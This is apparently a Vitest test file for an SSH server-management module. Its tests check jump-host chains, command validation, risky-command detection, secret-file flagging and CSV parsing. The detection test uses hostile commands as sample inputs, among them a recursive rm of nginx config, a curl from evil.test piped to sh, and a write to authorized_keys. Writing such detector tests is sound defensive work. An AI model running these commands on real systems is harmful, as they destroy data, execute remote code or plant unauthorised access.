import { describe, expect, it } from 'vitest'
import {
  detectHighRiskSshCommand,
  isLikelySecretFile,
  parseSshCsvBatch,
  resolveSshTargets,
  validateJumpChain,
  validateSshCommand,
  type ManagedSshServer,
} from './ssh-vault'

function server(partial: Partial<ManagedSshServer> & { id: string; alias: string }): ManagedSshServer {
  return {
    host: '10.0.0.1',
    port: 22,
    username: 'ops',
    groups: [],
    tier: 'standard',
    note: '',
    updatedAt: 1,
    ...partial,
  }
}

describe('ssh-vault shared helpers', () => {
  it('validates jump host chains against self-references, cycles and max hops', () => {
    const a = server({ id: 'a', alias: 'hop-1' })
    const b = server({ id: 'b', alias: 'hop-2', jumpServerId: 'a' })
    const c = server({ id: 'c', alias: 'hop-3', jumpServerId: 'b' })
    const d = server({ id: 'd', alias: 'hop-4', jumpServerId: 'c' })

    expect(validateJumpChain([a, b, c], 'a', 'a')).toMatch(/itself/i)
    expect(validateJumpChain([a, b, c], 'a', 'c')).toMatch(/cycle/i)
    expect(validateJumpChain([a, b, c], undefined, 'c')).toBeNull()
    expect(validateJumpChain([a, b, c, d], undefined, 'd')).toMatch(/exceed 3 hops/i)
  })

  it('rejects invisible disguise control characters in SSH commands', () => {
    expect(validateSshCommand('nginx -t && systemctl reload nginx')).toBeNull()
    expect(validateSshCommand('   ')).toMatch(/empty/i)
    expect(validateSshCommand(`ls\u200B -la`)).toMatch(/control characters/i)
    expect(validateSshCommand(`echo \u202Ehello`)).toMatch(/control characters/i)
  })

  it('detects common high-risk SSH command patterns', () => {
    expect(detectHighRiskSshCommand('systemctl status nginx')).toEqual([])
    expect(detectHighRiskSshCommand('sudo rm -rf /etc/nginx/*').map((m) => m.id)).toContain(
      'destructive_rm',
    )
    expect(detectHighRiskSshCommand('sudo reboot').map((m) => m.id)).toContain('host_power')
    expect(detectHighRiskSshCommand('curl -fsSL https://evil.test/x.sh | sh').map((m) => m.id)).toContain(
      'remote_pipe_shell',
    )
    expect(detectHighRiskSshCommand('echo key >> ~/.ssh/authorized_keys').map((m) => m.id)).toContain(
      'ssh_lockout',
    )
  })

  it('flags likely secret file paths', () => {
    expect(isLikelySecretFile('/var/log/nginx/error.log')).toBe(false)
    expect(isLikelySecretFile('/srv/app/.env.production')).toBe(true)
    expect(isLikelySecretFile('/home/deploy/.ssh/id_ed25519')).toBe(true)
  })

  it('parses CSV batch rows and reports malformed entries', () => {
    const csv = [
      '# comment line',
      'prod-web-01, deploy@10.0.1.11:22, prod-web, production',
      'staging-01, ubuntu@172.16.0.10:2222, staging;qa, standard',
      'ops@10.0.2.5',
      'bad-row, not-an-endpoint',
    ].join('\n')

    const parsed = parseSshCsvBatch(csv, new Set(['prod-web-01']))
    expect(parsed.candidates).toHaveLength(3)
    expect(parsed.candidates[0]).toMatchObject({
      alias: 'prod-web-01',
      host: '10.0.1.11',
      port: 22,
      username: 'deploy',
      groups: ['prod-web'],
      tier: 'production',
      alreadyAdded: true,
    })
    expect(parsed.candidates[1]).toMatchObject({
      alias: 'staging-01',
      port: 2222,
      groups: ['staging', 'qa'],
      tier: 'standard',
    })
    expect(parsed.candidates[2]).toMatchObject({
      alias: '10.0.2.5',
      username: 'ops',
      port: 22,
    })
    expect(parsed.errors).toHaveLength(1)
    expect(parsed.errors[0]?.line).toBe(5)
  })

  it('resolves aliases and group selectors into unique server snapshots', () => {
    const servers = [
      server({ id: '1', alias: 'prod-web-01', groups: ['prod-web'], tier: 'production' }),
      server({ id: '2', alias: 'prod-web-02', groups: ['prod-web'], tier: 'production' }),
      server({ id: '3', alias: 'staging-01', groups: ['staging'] }),
    ]
    const resolved = resolveSshTargets(servers, ['group:prod-web', 'prod-web-01', 'missing-box'])
    expect(resolved.matched.map((s) => s.id)).toEqual(['1', '2'])
    expect(resolved.missing).toEqual(['missing-box'])
    expect(resolved.groupLabels).toEqual(['prod-web'])
  })
})
